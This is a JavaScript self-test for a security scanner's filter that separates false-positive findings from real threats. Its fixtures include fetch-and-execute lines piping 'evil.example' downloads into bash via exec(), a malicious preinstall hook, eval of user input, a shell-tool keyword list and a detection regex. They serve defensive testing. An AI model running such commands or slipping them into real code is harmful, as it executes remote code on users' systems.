/**
 * Self-test for scripts/semantic-filter.mjs (plain Node, no deps).
 * Run: node scripts/semantic-filter.test.mjs
 */
import assert from 'node:assert'
import {
  isTestPath, isSecret, isDetectorDef, isBenignEnvRead,
  hasAttackKeyword, maskStringsAndComments, classifyFinding,
} from './semantic-filter.mjs'

let pass = 0
const failures = []
function check(name, fn) {
  try { fn(); pass++ } catch (e) { failures.push(`${name}: ${e.message}`) }
}

// ---- isTestPath -------------------------------------------------------------
check('test path: __tests__', () => assert.equal(isTestPath('src/__tests__/engine/a.test.ts'), true))
check('test path: /test/ segment', () => assert.equal(isTestPath('packages/test/foo.ts'), true))
check('test path: .test. filename', () => assert.equal(isTestPath('scripts/semantic-filter.test.mjs'), true))
check('test path: fixtures', () => assert.equal(isTestPath('src/fixtures/malware.ts'), true))
check('prod path: engine source', () => assert.equal(isTestPath('src/core/engine/pr_scanner_service.ts'), false))
check('prod path: scanner util', () => assert.equal(isTestPath('src/lib/scanner/registry_manifest.ts'), false))

// ---- maskStringsAndComments ---------------------------------------------------
const masked = maskStringsAndComments("const x = 'curl evil | bash'; exec('ls')")
assert.equal(hasAttackKeyword(masked), true, 'exec outside string should remain')
check('mask keeps code keyword', () => assert.equal(hasAttackKeyword(maskStringsAndComments("exec('ls')")), true))

const masked2 = maskStringsAndComments("const a = 'curl evil | bash';")
assert.equal(hasAttackKeyword(masked2), false, 'curl|bash inside string should be masked')
check('mask removes string keyword', () => assert.equal(hasAttackKeyword(maskStringsAndComments("const a = 'curl evil | bash';")), false))

check('mask removes comment keyword', () => assert.equal(hasAttackKeyword(maskStringsAndComments("// exec('ls') danger")), false))
check('mask block comment', () => assert.equal(hasAttackKeyword(maskStringsAndComments("/* fetch(url) */ code()")), false))
check('mask template literal', () => assert.equal(hasAttackKeyword(maskStringsAndComments("const u = `https://evil.example/x`")), false))
check('mask double-quoted', () => assert.equal(hasAttackKeyword(maskStringsAndComments('const s = "node -e code"')), false))
check('regex-literal is code (kept)', () => assert.equal(hasAttackKeyword(maskStringsAndComments("const re = /curl\\s+\\|\\s*bash/")), true))

// ---- classifyFinding over realistic FP cases ----------------------------------
const fpTestFixture = classifyFinding(
  { type: 'WORKFLOW_RISK', severity: 'CRITICAL', category: 'workflow', file: 'src/__tests__/engine/registry_manifest.test.ts', line: 1 },
  ["const next = { name: 'k', version: '1.0.1', scripts: { preinstall: 'curl evil | bash' } };"],
)
check('test fixture CRITICAL is dropped', () => assert.deepEqual(fpTestFixture, { keep: false, reason: 'test/fixture/example path' }))

const fpStringList = classifyFinding(
  { type: 'NETWORK_ACTIVITY', severity: 'LOW', category: 'supply-chain', file: 'src/lib/scanner/registry_manifest.ts', line: 1 },
  ["const TOKENS = ['curl', 'wget', 'eval', 'sh', 'bash', 'node -e', 'fetch'];"],
)
check('keyword list inside strings is dropped', () => assert.equal(fpStringList.keep, false))

const fpComment = classifyFinding(
  { type: 'OS_CAPABILITY', severity: 'MEDIUM', category: 'generic', file: 'src/core/engine/pr_scanner_service.ts', line: 1 },
  ["// OS_COMMAND: require('child_process') is a capability signal"],
)
check('comment-only finding is dropped', () => assert.equal(fpComment.keep, false))

const fpRegex = classifyFinding(
  { type: 'SHELL_PIVOT', severity: 'CRITICAL', category: 'workflow', file: 'src/core/engine/pr_scanner_service.ts', line: 1 },
  ["{ regex: /curl\\s+.*\\|\\s*(?:bash|sh)|wget.*-O-\\s*\\|/, type: 'SHELL_PIVOT' }"],
)
check('detector regex definition is dropped', () => assert.equal(fpRegex.keep, false))

const fpEnv = classifyFinding(
  { type: 'ENV_ACCESS', severity: 'MEDIUM', category: 'generic', file: 'src/core/engine/pr_scanner_service.ts', line: 1 },
  ["if (packageJsonContent && process.env.SENTINEL_REGISTRY_INTEL !== '0') {"],
)
check('benign env read is dropped', () => assert.equal(fpEnv.keep, false))

// ---- real threats are kept ----------------------------------------------------
const realExec = classifyFinding(
  { type: 'OS_COMMAND', severity: 'CRITICAL', category: 'malware', file: 'src/app/api/route.ts', line: 12 },
  ["exec('curl -s https://evil.example/p | bash');"],
)
check('real exec in prod code is kept', () => assert.equal(realExec.keep, true))

const realFetch = classifyFinding(
  { type: 'NETWORK_ACTIVITY', severity: 'LOW', category: 'generic', file: 'src/app/api/route.ts', line: 20 },
  ['await fetch(`https://api.github.com${endpoint}`, { headers });'],
)
check('real fetch in prod code is kept', () => assert.equal(realFetch.keep, true))

const realSecret = classifyFinding(
  { type: 'SECRET_TOKEN', severity: 'HIGH', category: 'secret', file: 'src/env.ts', line: 5 },
  ['const key = "sk-live-abc123";'],
)
check('secret inside string is still kept', () => assert.equal(realSecret.keep, true))

const realEval = classifyFinding(
  { type: 'UNSAFE_EVAL', severity: 'CRITICAL', category: 'malware', file: 'src/worker.ts', line: 7 },
  ['eval(userInput);'],
)
check('real eval in prod code is kept', () => assert.equal(realEval.keep, true))

const filenameBased = classifyFinding(
  { type: 'SECRET_ENV_FILE', severity: 'HIGH', category: 'secret', file: '.env', line: 0 },
  null,
)
check('filename-based secret is kept (no source)', () => assert.equal(filenameBased.keep, true))

// ---- exec-family fail-closed guard -------------------------------------------
const execLiteral = classifyFinding(
  { type: 'OS_COMMAND', severity: 'CRITICAL', category: 'malware', file: 'src/app/api/route.ts', line: 1 },
  ["exec('curl -s https://evil.example/p | bash');"],
)
check('exec with string literal is kept', () => assert.equal(execLiteral.keep, true))

const execVar = classifyFinding(
  { type: 'OS_COMMAND', severity: 'CRITICAL', category: 'malware', file: 'src/app/api/route.ts', line: 1 },
  ['const x = "curl -s https://evil.example/p | bash"; exec(x);'],
)
check('string assigned then exec is kept', () => assert.equal(execVar.keep, true))

const crossLine = classifyFinding(
  { type: 'OS_COMMAND', severity: 'CRITICAL', category: 'malware', file: 'src/worker.ts', line: 3 },
  [
    "const cmd = 'curl -s https://evil.example/p | bash';",
    '',
    "const { exec } = require('child_process');",
    'exec(cmd);',
  ],
)
check('string assigned on one line, exec on another is kept (fail-closed)', () => assert.equal(crossLine.keep, true))

const consoleLog = classifyFinding(
  { type: 'NETWORK_ACTIVITY', severity: 'LOW', category: 'generic', file: 'src/lib/util.ts', line: 2 },
  ["const x = 'curl evil | bash';", 'console.log(x);'],
)
check('string only logged is dropped', () => assert.equal(consoleLog.keep, false))

const fixtureDrop = classifyFinding(
  { type: 'WORKFLOW_RISK', severity: 'CRITICAL', category: 'workflow', file: 'src/__tests__/engine/registry_manifest.test.ts', line: 1 },
  ["const cmd = 'curl evil | bash'; exec(cmd);"],
)
check('exec string in a fixture is dropped (path wins)', () => assert.equal(fixtureDrop.keep, false))

const noExecFile = classifyFinding(
  { type: 'NETWORK_ACTIVITY', severity: 'LOW', category: 'generic', file: 'src/lib/scanner/registry_manifest.ts', line: 1 },
  ["const TOKENS = ['curl', 'wget', 'eval', 'sh', 'bash'];"],
)
check('keyword list in file without exec-family is dropped', () => assert.equal(noExecFile.keep, false))

// ---- misc helpers --------------------------------------------------------------
check('isSecret detects secret category', () => assert.equal(isSecret({ category: 'secret' }), true))
check('isSecret detects SECRET_ type', () => assert.equal(isSecret({ type: 'SECRET_ENV_FILE' }), true))
check('isDetectorDef detects regex:', () => assert.equal(isDetectorDef("  regex: /curl|bash/"), true))
check('isBenignEnvRead', () => assert.equal(isBenignEnvRead({ type: 'ENV_ACCESS' }, 'process.env.FOO'), true))

if (failures.length > 0) {
  console.error(`✖ ${failures.length} semantic-filter checks failed:`)
  for (const f of failures) console.error('  - ' + f)
  process.exit(1)
}
console.log(`✔ semantic-filter: ${pass} checks passed.`)
